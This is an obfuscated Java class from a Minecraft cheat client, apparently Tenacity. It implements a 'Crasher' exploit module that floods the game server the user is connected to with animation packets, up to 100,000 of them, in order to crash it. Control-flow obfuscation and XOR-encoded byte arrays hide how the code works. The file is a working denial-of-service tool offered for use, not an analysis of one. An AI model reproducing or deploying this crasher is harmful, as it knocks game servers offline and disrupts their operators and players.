package dev.tenacity;

import java.io.IOException;
import java.nio.charset.Charset;
import java.nio.charset.StandardCharsets;
import java.util.Random;
import net.minecraft.client.Minecraft;
import net.minecraft.client.entity.EntityPlayerSP;
import net.minecraft.client.network.NetHandlerPlayClient;
import net.minecraft.network.play.client.C0APacketAnimation;
import thpirxhcgbnlbfjy.xrwijzytesdfpioq;

public final class C27 extends C73 {
    private final C61 f112;
    private static int f113;
    private transient int f114;
    private static String[] f115 = new String[19];

    public C27() {
        super("Crasher", C16.EXPLOIT, "Crashes the server you're on with specified method");
        int var24 = 1822658935 ^ 1543538644;
        
        String var2 = "Crasher";
        C16 var3 = C16.EXPLOIT;
        String var4 = "Crashes the server you're on with specified method";
        
        var24 = m122(var24, 584423333);
        var24 = 1793002554 ^ 11851581 ^ Integer.parseInt("2015189505");
        this.f114 = 1692726435 ^ f113;

        while (true) {
            switch (xrwijzytesdfpioq.yepwdmrfzvverunt(var24)) {
                case 63277965:
                    var24 ^= 1567358453;
                case 187863358:
                    var24 = 1567679565 ^ var24;
                    C27 var13 = this;
                    String var18 = "Packet Amount";
                    double var5 = 10000.0;
                    double var7 = 100000.0;
                    double var9 = 1000.0;
                    double var11 = 1.0;
                    C61 var15 = new C61(var18, var5, var7, var9, var11);
                    var13.f112 = var15;
                    var24 = 1564546523 ^ var24;
                    C27 var14 = this;
                    byte var16 = 1;
                    C41[] var17 = new C41[var16];
                    byte var19 = 0;
                    C27 var20 = this;
                    C61 var21 = var20.f112;
                    var17[var19] = var21;
                    var14.addSettings(var17);
                    var24 = 1029404177 ^ var24;
                    return;
                case 960911280:
                    break;
                case 1645907958:
                default:
                    throw new RuntimeException();
            }
        }
    }

    @Override
    public void onMotionEvent(C108 par0) {
        int var18 = 116232447 ^ 1437547913 ^ 1221544563;
        if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == -596690904) {
            var18 = 862291259 ^ var18;
            byte var2 = (byte)(686318142 ^ var18);
            int var5 = var2;
            if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == 1195577841) {
                var18 = 321904396 ^ var18;

                while (true) {
                    int var6 = var5;
                    double var7 = var6;
                    C27 var4 = this;
                    C61 var13 = var4.f112;
                    Double var14 = var13.getValue();
                    double var15 = var14;
                    double var30;
                    int var9 = (var30 = var7 - var15) == 0.0 ? 0 : (var30 < 0.0 ? -1 : 1);
                    if (var9 >= (1002945842 ^ var18)) {
                        var18 = m122(var18, 1103545044);
                        return;
                    }

                    if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -566367855) {
                        do {
                            while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -566367855) {
                            }
                        } while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != (1158165210 ^ var18));

                        int var29 = 1602160500 ^ var18;
                        throw new IllegalAccessException("double");
                    }

                    var18 = 714577302 ^ var18;
                    Minecraft var10 = mc;
                    EntityPlayerSP var11 = var10.thePlayer;
                    NetHandlerPlayClient var12 = var11.sendQueue;
                    C0APacketAnimation var3 = new C0APacketAnimation();
                    var12.addToSendQueue(var3);
                    if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -1971239648) {
                        break;
                    }

                    var18 = 767435954 ^ var18;
                    var5 += 1022233623 ^ var18;
                    if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -412065615) {
                        do {
                            while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -412065615) {
                            }
                        } while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != (1674587525 ^ var18));

                        int var25 = 855523454 ^ var18;
                        throw new IllegalAccessException("double");
                    }

                    var18 = m122(var18, 1153583976);

                    try {
                        if (xrwijzytesdfpioq.yepwdmrfzvverunt(var18) != 148222632) {
                            throw null;
                        }

                        throw new RuntimeException();
                    } catch (RuntimeException var19) {
                        switch (xrwijzytesdfpioq.duwydbkooqcxqanh(var18)) {
                            case -1050526733:
                                var18 = m122(var18, 1465511927);
                                break;
                            case 1559128346:
                                var18 = 1692951978 ^ var18;
                                break;
                            default:
                                throw new IOException("Error in hash");
                        }

                        if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != 2074952777) {
                            break;
                        }

                        var18 = 347215291 ^ var18;
                    }
                }
            }

            while (true) {
                while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -1971239648) {
                }

                if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == (178208304 ^ var18)) {
                    int var26 = 410444627 ^ var18;
                    if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == 1195577841
                        && xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == (546847051 ^ var18)) {
                        var26 = 2099066774 ^ var18;
                        if (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == 2074952777
                            && xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) == (1839695780 ^ var18)) {
                            var26 = 1315119896 ^ var18;
                            throw new RuntimeException();
                        }
                    }
                }
            }
        } else {
            do {
                while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != -596690904) {
                }
            } while (xrwijzytesdfpioq.ziwgrbydnjojekxy(var18) != (1749014887 ^ var18));

            int var10000 = 1408615729 ^ var18;
            throw new IllegalAccessException("double");
        }
    }

    static {
        f115[0] = "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣤⣤⣤⣤⣤⣶⣦⣤⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀";
        f115[1] = "⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⡿⠛⠉⠙⠛⠛⠛⠛⠻⢿⣿⣷⣤⡀⠀⠀⠀⠀⠀";
        f115[2] = "⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⠋⠀⠀⠀⠀⠀⠀⠀⢀⣀⣀⠈⢻⣿⣿⡄⠀⠀⠀⠀";
        f115[3] = "⠀⠀⠀⠀⠀⠀⠀⣸⣿⡏⠀⠀⠀⣠⣶⣾⣿⣿⣿⠿⠿⠿⢿⣿⣿⣿⣄⠀⠀⠀";
        f115[4] = "⠀⠀⠀⠀⠀⠀⠀⣿⣿⠁⠀⠀⢰⣿⣿⣯⠁⠀⠀⠀⠀⠀⠀⠀⠈⠙⢿⣷⡄⠀";
        f115[5] = "⠀⠀⣀⣤⣴⣶⣶⣿⡟⠀⠀⠀⢸⣿⣿⣿⣆⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣷⠀";
        f115[6] = "⠀⢰⣿⡟⠋⠉⣹⣿⡇⠀⠀⠀⠘⣿⣿⣿⣿⣷⣦⣤⣤⣤⣶⣶⣶⣶⣿⣿⣿⠀";
        f115[7] = "⠀⢸⣿⡇⠀⠀⣿⣿⡇⠀⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠃⠀";
        f115[8] = "⠀⣸⣿⡇⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠉⠻⠿⣿⣿⣿⣿⡿⠿⠿⠛⢻⣿⡇⠀⠀";
        f115[9] = "⠀⣿⣿⠁⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣧⠀⠀";
        f115[10] = "⠀⣿⣿⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀";
        f115[11] = "⠀⣿⣿⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀";
        f115[12] = "⠀⢿⣿⡆⠀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⡇⠀⠀";
        f115[13] = "⠀⠸⣿⣧⡀⠀⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⠃⠀⠀";
        f115[14] = "⠀⠀⠛⢿⣿⣿⣿⣿⣇⠀⠀⠀⠀⠀⣰⣿⣿⣷⣶⣶⣶⣶⠶⠀⢠⣿⣿⠀⠀⠀";
        f115[15] = "⠀⠀⠀⠀⠀⠀⠀⣿⣿⠀⠀⠀⠀⠀⣿⣿⡇⠀⣽⣿⡏⠁⠀⠀⢸⣿⡇⠀⠀⠀";
        f115[16] = "⠀⠀⠀⠀⠀⠀⠀⣿⣿⠀⠀⠀⠀⠀⣿⣿⡇⠀⢹⣿⡆⠀⠀⠀⣸⣿⠇⠀⠀⠀";
        f115[17] = "⠀⠀⠀⠀⠀⠀⠀⢿⣿⣦⣄⣀⣠⣴⣿⣿⠁⠀⠈⠻⣿⣿⣿⣿⡿⠏⠀⠀⠀⠀";
        f115[18] = "⠀⠀⠀⠀⠀⠀⠀⠈⠛⠻⠿⠿⠿⠿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀";
        int var3 = new Random(-685316219987108072L).nextInt();
        f113 = 1109708865 ^ var3;
    }

    public static String nwyzvlastb(byte[] par0, byte[] par1, int par2) {
        int var3 = par2;
        String var9 = Integer.toString(var3);
        byte[] var10 = var9.getBytes();
        byte[] var7 = var10;
        byte var11 = 0;
        int var8 = var11;

        while (true) {
            int var12 = var8;
            byte[] var4 = par0;
            int var16 = var4.length;
            if (var12 >= var16) {
                byte[] var25 = par0;
                Charset var30 = StandardCharsets.UTF_16;
                return new String(var25, var30);
            }

            byte[] var13 = par0;
            int var17 = var8;
            byte var19 = var13[var17];
            byte[] var26 = var7;
            int var5 = var8;
            byte[] var6 = var7;
            int var34 = var6.length;
            int var31 = var5 % var34;
            byte var27 = var26[var31];
            int var20 = var19 ^ var27;
            byte var21 = (byte)var20;
            var13[var17] = var21;
            byte[] var14 = par0;
            int var18 = var8;
            byte var22 = var14[var18];
            byte[] var28 = par1;
            int var32 = var8;
            byte[] var35 = par1;
            int var36 = var35.length;
            int var33 = var32 % var36;
            byte var29 = var28[var33];
            int var23 = var22 ^ var29;
            byte var24 = (byte)var23;
            var14[var18] = var24;
            var8++;
        }
    }

    private static byte[] m121() {
        return new byte[]{
            67,
            40,
            10,
            41,
            98,
            23,
            1,
            53,
            99,
            118,
            8,
            65,
            6,
            63,
            6,
            51,
            4,
            126,
            18,
            56,
            48,
            59,
            49,
            62,
            44,
            32,
            22,
            31,
            90,
            29,
            24,
            85,
            8,
            4,
            70,
            105,
            30,
            22,
            46,
            37,
            6,
            112,
            25,
            30,
            112,
            23,
            41,
            45,
            9,
            84,
            105,
            27,
            28,
            83,
            92,
            79,
            123,
            125,
            24,
            117,
            100,
            20,
            102,
            103,
            48,
            60,
            85,
            98,
            70,
            30,
            17,
            111,
            72,
            84,
            48,
            70,
            115,
            3,
            122,
            81,
            63,
            97,
            3,
            16,
            46,
            8,
            50,
            90,
            19,
            20,
            63,
            109,
            27,
            122,
            120,
            76,
            48,
            115,
            120,
            113,
            116,
            68,
            30,
            36,
            30,
            17,
            15,
            96,
            112,
            95,
            52,
            87
        };
    }

    private static int m122(int par0, int par1) {
        return par1 ^ par0;
    }
}
